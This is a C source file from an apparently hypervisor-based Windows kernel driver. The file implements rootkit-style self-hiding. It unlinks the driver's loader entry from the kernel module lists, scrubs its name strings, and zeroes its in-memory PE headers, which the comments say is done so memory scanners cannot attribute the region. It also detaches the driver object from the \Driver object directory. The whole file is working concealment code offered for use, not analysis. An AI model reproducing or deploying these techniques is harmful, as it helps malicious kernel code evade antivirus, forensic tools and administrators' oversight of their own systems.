// hypervisor/src/stealth.c
// Self-hiding for the loaded driver image; see stealth.h for the contract.
//
// The module-list unlink touches only the three leading LIST_ENTRYs of the
// kernel loader entry (KLDR_DATA_TABLE_ENTRY), whose layout has been stable
// since NT4. The unload path (MiProcessLoaderEntry) removes the entry through
// its own Flink/Blink, so self-linked lists make that removal a harmless
// no-op; the loaded-module hash chain is left intact for the same reason.
//
// The object-directory unlink walks the 37-bucket hash table of \Driver
// (OBJECT_DIRECTORY, unchanged since NT4) and detaches the entry whose object
// is our DRIVER_OBJECT. The detached entry is kept and re-inserted by
// StealthRepublishDriver before unload is armed, because NtUnloadDriver and
// SCM stop resolve \Driver\Velum by name.
#include <ntifs.h>
#include "common.h"
#include "stealth.h"

// Kernel loader entry. Only the leading fields are referenced; everything
// after BaseDllName is layout-versioned and left untouched.
typedef struct _HV_LDR_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} HV_LDR_ENTRY, *PHV_LDR_ENTRY;

#define HV_OBJECT_DIRECTORY_BUCKETS 37u

typedef struct _HV_OBJECT_DIRECTORY_ENTRY {
    struct _HV_OBJECT_DIRECTORY_ENTRY *ChainLink;
    PVOID Object;
    ULONG HashValue;
} HV_OBJECT_DIRECTORY_ENTRY, *PHV_OBJECT_DIRECTORY_ENTRY;

typedef struct _HV_OBJECT_DIRECTORY {
    PHV_OBJECT_DIRECTORY_ENTRY HashBuckets[HV_OBJECT_DIRECTORY_BUCKETS];
} HV_OBJECT_DIRECTORY, *PHV_OBJECT_DIRECTORY;

// Exported by ntoskrnl but not declared in the WDK headers.
NTSYSCALLAPI NTSTATUS NTAPI ObOpenObjectByName(
    _In_ POBJECT_ATTRIBUTES ObjectAttributes,
    _In_opt_ POBJECT_TYPE ObjectType,
    _In_ KPROCESSOR_MODE AccessMode,
    _In_opt_ PACCESS_STATE AccessState,
    _In_ ACCESS_MASK DesiredAccess,
    _Inout_opt_ PVOID ParseContext,
    _Out_ PHANDLE Handle);

#define HV_DIRECTORY_QUERY 0x0001u // DIRECTORY_QUERY

// The detached \Driver entry, retained for republish. g_HiddenDirectory keeps
// its reference until republish so the bucket array cannot move underneath it.
static PHV_OBJECT_DIRECTORY g_HiddenDirectory;
static PHV_OBJECT_DIRECTORY_ENTRY g_HiddenEntry;
static ULONG g_HiddenBucket;

static VOID StealthUnlink(PLIST_ENTRY Entry)
{
    PLIST_ENTRY flink = Entry->Flink;
    PLIST_ENTRY blink = Entry->Blink;
    blink->Flink = flink;
    flink->Blink = blink;
    Entry->Flink = Entry;
    Entry->Blink = Entry;
}

static VOID StealthScrubName(PUNICODE_STRING Name)
{
    if (Name->Buffer != NULL) {
        RtlZeroMemory(Name->Buffer, Name->MaximumLength);
    }
    Name->Length = 0;
}

static NTSTATUS StealthHideModule(PDRIVER_OBJECT DriverObject)
{
    PHV_LDR_ENTRY entry = (PHV_LDR_ENTRY)DriverObject->DriverSection;
    if (entry == NULL || entry->DllBase != (PVOID)DriverObject->DriverStart) {
        return STATUS_NOT_FOUND;
    }
    StealthUnlink(&entry->InLoadOrderLinks);
    StealthUnlink(&entry->InMemoryOrderLinks);
    StealthUnlink(&entry->InInitializationOrderLinks);
    // Scrub the image path and base name so any stale reference (for example
    // the unloaded-driver record written at unload) carries no name.
    StealthScrubName(&entry->FullDllName);
    StealthScrubName(&entry->BaseDllName);
    return STATUS_SUCCESS;
}

// Zero the in-memory PE headers of the loaded image. With the module entry
// unlinked, the MZ/PE signature at the image base is what memory scanners
// key on to attribute the region to a driver. The page is mapped through
// MmMapIoSpace so the read-only header protection of the original mapping is
// irrelevant; nothing in the kernel reads a running driver's headers, and the
// unload path works from the loader entry, not the image.
static NTSTATUS StealthScrubImageHeaders(PDRIVER_OBJECT DriverObject)
{
    PHYSICAL_ADDRESS pa;
    PVOID mapping;
    if (DriverObject->DriverStart == NULL ||
        DriverObject->DriverSize < PAGE_SIZE) {
        return STATUS_NOT_FOUND;
    }
    pa = MmGetPhysicalAddress(DriverObject->DriverStart);
    if (pa.QuadPart == 0) { return STATUS_NOT_FOUND; }
    mapping = MmMapIoSpace(pa, PAGE_SIZE, MmNonCached);
    if (mapping == NULL) { return STATUS_INSUFFICIENT_RESOURCES; }
    RtlZeroMemory(mapping, PAGE_SIZE);
    MmUnmapIoSpace(mapping, PAGE_SIZE);
    return STATUS_SUCCESS;
}

static NTSTATUS StealthHideDriverObject(PDRIVER_OBJECT DriverObject)
{
    UNICODE_STRING name = RTL_CONSTANT_STRING(L"\\Driver");
    OBJECT_ATTRIBUTES attributes;
    PHV_OBJECT_DIRECTORY directory = NULL;
    HANDLE handle = NULL;
    NTSTATUS status;
    ULONG bucket;

    InitializeObjectAttributes(&attributes, &name,
        OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    status = ObOpenObjectByName(&attributes, NULL, KernelMode, NULL,
        HV_DIRECTORY_QUERY, NULL, &handle);
    if (!NT_SUCCESS(status)) { return status; }
    status = ObReferenceObjectByHandle(handle, HV_DIRECTORY_QUERY, NULL,
        KernelMode, (PVOID *)&directory, NULL);
    ZwClose(handle);
    if (!NT_SUCCESS(status)) { return status; }

    for (bucket = 0; bucket < HV_OBJECT_DIRECTORY_BUCKETS; ++bucket) {
        PHV_OBJECT_DIRECTORY_ENTRY *link = &directory->HashBuckets[bucket];
        while (*link != NULL) {
            if ((*link)->Object == DriverObject) {
                g_HiddenEntry = *link;
                g_HiddenBucket = bucket;
                *link = (*link)->ChainLink;
                g_HiddenDirectory = directory; // reference retained for republish
                return STATUS_SUCCESS;
            }
            link = &(*link)->ChainLink;
        }
    }
    ObDereferenceObject(directory);
    return STATUS_NOT_FOUND;
}

NTSTATUS StealthHideDriver(PDRIVER_OBJECT DriverObject)
{
    NTSTATUS status = StealthHideModule(DriverObject);
    if (!NT_SUCCESS(status)) {
        HV_ERROR("STEALTH: loader-entry unlink failed 0x%08lX\n", (ULONG)status);
        return status;
    }
    status = StealthScrubImageHeaders(DriverObject);
    if (!NT_SUCCESS(status)) {
        HV_ERROR("STEALTH: image-header scrub failed 0x%08lX\n", (ULONG)status);
        return status;
    }
    status = StealthHideDriverObject(DriverObject);
    if (!NT_SUCCESS(status)) {
        HV_ERROR("STEALTH: \\Driver directory unlink failed 0x%08lX\n", (ULONG)status);
        return status;
    }
    HV_INFO("STEALTH: module lists and \\Driver entry detached\n");
    return STATUS_SUCCESS;
}

VOID StealthRepublishDriver(VOID)
{
    PHV_OBJECT_DIRECTORY directory = g_HiddenDirectory;
    PHV_OBJECT_DIRECTORY_ENTRY entry = g_HiddenEntry;
    if (directory == NULL || entry == NULL) { return; }
    g_HiddenDirectory = NULL;
    g_HiddenEntry = NULL;
    entry->ChainLink = directory->HashBuckets[g_HiddenBucket];
    directory->HashBuckets[g_HiddenBucket] = entry;
    ObDereferenceObject(directory);
    HV_INFO("STEALTH: \\Driver entry republished for unload\n");
}
